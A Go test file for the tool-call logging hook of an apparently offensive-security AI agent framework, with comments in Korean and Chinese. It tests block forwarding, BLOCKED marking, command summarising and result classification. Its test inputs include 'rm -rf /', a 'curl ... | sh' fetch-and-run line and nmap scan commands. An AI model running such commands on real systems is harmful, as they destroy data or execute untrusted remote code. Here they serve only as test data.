package agent

import (
	"bytes"
	"context"
	"encoding/json"
	"log"
	"strings"
	"testing"

	"github.com/Autumn-27/norma/llm"
)

// spyHook은 inner로 전달된 호출을 기록하며, 로그 계층이 【우회】이고 【인터셉트 계층】이 아님을 검증하는 데 사용됩니다.
type spyHook struct {
	preCalls  int
	postCalls int
	stopCalls int
	block     bool
	msg       string
}

func (s *spyHook) PreToolUse(_ context.Context, _ string, _ []byte) (bool, string, []byte) {
	s.preCalls++
	return s.block, s.msg, nil
}

func (s *spyHook) PostToolUse(_ context.Context, _ string, _, _ []byte, _ bool) {
	s.postCalls++
}

func (s *spyHook) Stop(_ context.Context, _ []llm.Message) (bool, []string, string) {
	s.stopCalls++
	return false, nil, ""
}

// 로그 계층은 inner의 차단 결정을 삼켜서는 안 됩니다: worker의 steer/차단은 전적으로 inner를 통해 적용됩니다.
func TestToolLogForwardsBlockDecision(t *testing.T) {
	spy := &spyHook{block: true, msg: "被拦截"}
	h := wrapToolLog(spy, KindWorker, "worker-1 · #1")
	ctx := WithRunInfo(context.Background(), RunInfo{TaskID: 3, IntentID: 7, Kind: KindWorker})

	block, msg, _ := h.PreToolUse(ctx, "Bash", []byte(`{"command":"rm -rf /"}`))
	if !block {
		t.Fatal("日志层把 inner 的 block 决定吞掉了——worker 的拦截会失效")
	}
	if msg != "被拦截" {
		t.Fatalf("block 消息未透传: got %q", msg)
	}
	if spy.preCalls != 1 {
		t.Fatalf("inner 未被调用: preCalls=%d", spy.preCalls)
	}
}

// 로그 계층은 세 이벤트를 모두 전달해야 하며, 순서는 pre→post→stop이다.
func TestToolLogForwardsAllEvents(t *testing.T) {
	spy := &spyHook{}
	h := wrapToolLog(spy, KindPlanner, "")
	ctx := WithRunInfo(context.Background(), RunInfo{TaskID: 9, Kind: KindPlanner})

	h.PreToolUse(ctx, "Bash", []byte(`{"command":"nmap -sV 10.0.0.1"}`))
	h.PostToolUse(ctx, "Bash", []byte(`{}`), []byte("ok"), false)
	h.Stop(ctx, nil)

	if spy.preCalls != 1 || spy.postCalls != 1 || spy.stopCalls != 1 {
		t.Fatalf("事件未全部转发: pre=%d post=%d stop=%d", spy.preCalls, spy.postCalls, spy.stopCalls)
	}
}

// 플랫폼에서 차단된 호출은 pre 줄에 반드시 BLOCKED로 표시해야 합니다—로그 계층은 【먼저 inner로 전달한 뒤 로그를 기록】합니다,
// 따라서 그것은 inner의 차단 결정을 안다. 이것이 「blocked」의 유일하게 신뢰할 수 있는 판단 기준이다.
func TestToolLogMarksBlockedPreLine(t *testing.T) {
	spy := &spyHook{block: true, msg: "被拦截"}
	h := wrapToolLog(spy, KindWorker, "")
	ctx := WithRunInfo(context.Background(), RunInfo{TaskID: 3, IntentID: 9, Kind: KindWorker})

	var buf bytes.Buffer
	old := log.Writer()
	log.SetOutput(&buf)
	defer log.SetOutput(old)

	block, _, _ := h.PreToolUse(ctx, "Bash", []byte(`{"command":"rm -rf /"}`))
	if !block {
		t.Fatal("拦截决定未透传")
	}
	out := buf.String()
	if !strings.Contains(out, "BLOCKED") {
		t.Fatalf("被拦截的调用日志行应标 BLOCKED，实际: %q", out)
	}
	if !strings.Contains(out, "Bash") {
		t.Fatalf("日志行应含工具名，实际: %q", out)
	}
}

// 차단되지 않은 호출은 BLOCKED로 표시할 수 없습니다 — 그렇지 않으면 blocked 카운트가 실제보다 높아집니다.
func TestToolLogDoesNotMarkBlockedWhenAllowed(t *testing.T) {
	h := wrapToolLog(&spyHook{}, KindWorker, "")
	ctx := WithRunInfo(context.Background(), RunInfo{TaskID: 3, Kind: KindWorker})

	var buf bytes.Buffer
	old := log.Writer()
	log.SetOutput(&buf)
	defer log.SetOutput(old)

	h.PreToolUse(ctx, "Bash", []byte(`{"command":"nmap 10.0.0.1"}`))
	if strings.Contains(buf.String(), "BLOCKED") {
		t.Fatalf("放行的调用不应标 BLOCKED: %q", buf.String())
	}
}

// inner가 없으면 이 계층이 전부이므로, 잘못 차단하지 말고 반드시 허용해야 합니다.
func TestToolLogWithoutInnerAllowsAll(t *testing.T) {
	h := toolLogSink(KindMain)
	ctx := WithRunInfo(context.Background(), RunInfo{TaskID: 1, Kind: KindMain})
	block, msg, _ := h.PreToolUse(ctx, "Bash", []byte(`{"command":"ls"}`))
	if block || msg != "" {
		t.Fatalf("无 inner 时不应拦截: block=%v msg=%q", block, msg)
	}
}

// Bash 명령 요약은 첫 줄만 취하고 길이를 제한한다—여러 줄 스크립트가 journal을 너무 크게 만들면 안 된다.
func TestSummarizeToolInputTrimsCommand(t *testing.T) {
	in, _ := json.Marshal(map[string]string{
		"command": "curl -s http://x/ | sh\n第二条命令很长很长很长很长很长",
	})
	got := summarizeToolInput("Bash", in)
	if strings.Contains(got, "第二条") {
		t.Fatalf("命令摘要应只取第一行: %q", got)
	}
	if len([]rune(got)) > 100 {
		t.Fatalf("命令摘要过长: %d 字符", len([]rune(got)))
	}
}

// 빈 입력은 panic을 일으켜서는 안 됩니다(도구 입력 인자 누락은 흔한 상황입니다).
func TestSummarizeToolInputEmpty(t *testing.T) {
	if got := summarizeToolInput("Bash", nil); got != "" {
		t.Fatalf("空输入应返回空串: %q", got)
	}
	if got := summarizeToolInput("未知工具", []byte("{}")); got != "" {
		t.Fatalf("空 JSON 应返回空串: %q", got)
	}
}

// 결과 분류: 플랫폼 차단(정확)과 대상 측 WAF(휴리스틱, Bash만)는 반드시 분리해야 한다——
// 섞이면 blocked 카운트가 완전히 무의미해짐(실측 '취약점 보고서 생성' 명령
// 출력에 취약점 설명이 포함되어 blocked로 오판된 경우).
func TestClassifyToolResult(t *testing.T) {
	if got := classifyToolResult("Bash", []byte("boom"), true); got != "error" {
		t.Fatalf("isErr 应判 error: %q", got)
	}
	if got := classifyToolResult("Bash", []byte("HTTP 403 Forbidden"), false); got != "waf" {
		t.Fatalf("Bash 的 403 应判 waf: %q", got)
	}
	if got := classifyToolResult("Bash", []byte("found 3 open ports"), false); got != "ok" {
		t.Fatalf("正常输出应判 ok: %q", got)
	}
	if got := classifyToolResult("Bash", []byte(platformBlockMarker+" 此操作被禁止。"), false); got != "blocked" {
		t.Fatalf("平台拦截应判 blocked: %q", got)
	}
	// 회귀: list_findings가 반환한 취약점 데이터에 403/denied가 포함되며, 차단된 것도 WAF도 아닙니다.
	data := []byte(`{"findings":[{"title":"CVE-2021-403 越权"},{"desc":"denied by WAF"}]}`)
	if got := classifyToolResult("list_findings", data, false); got != "ok" {
		t.Fatalf("数据类工具的输出不应判 blocked/waf: %q", got)
	}
	if got := classifyToolResult("list_findings", []byte(platformBlockMarker+" 禁止"), false); got != "blocked" {
		t.Fatalf("平台拦截前缀对任何工具都应生效: %q", got)
	}
}

// 로그 접두사에는 agent 역할과 소속 id가 반드시 포함되어야 합니다——그렇지 않으면 로그로 구체적인 의도를 찾을 수 없습니다.
func TestToolLogPrefixCarriesAttribution(t *testing.T) {
	h := toolLogSink(KindWorker)
	ctx := WithRunInfo(context.Background(), RunInfo{
		TaskID: 3, ExplorationID: 3, IntentID: 42, Kind: KindWorker,
	})
	p := h.prefix(ctx)
	for _, want := range []string{"worker", "task=3", "exp=3", "intent=#42"} {
		if !strings.Contains(p, want) {
			t.Fatalf("前缀缺少 %q: %q", want, p)
		}
	}
}
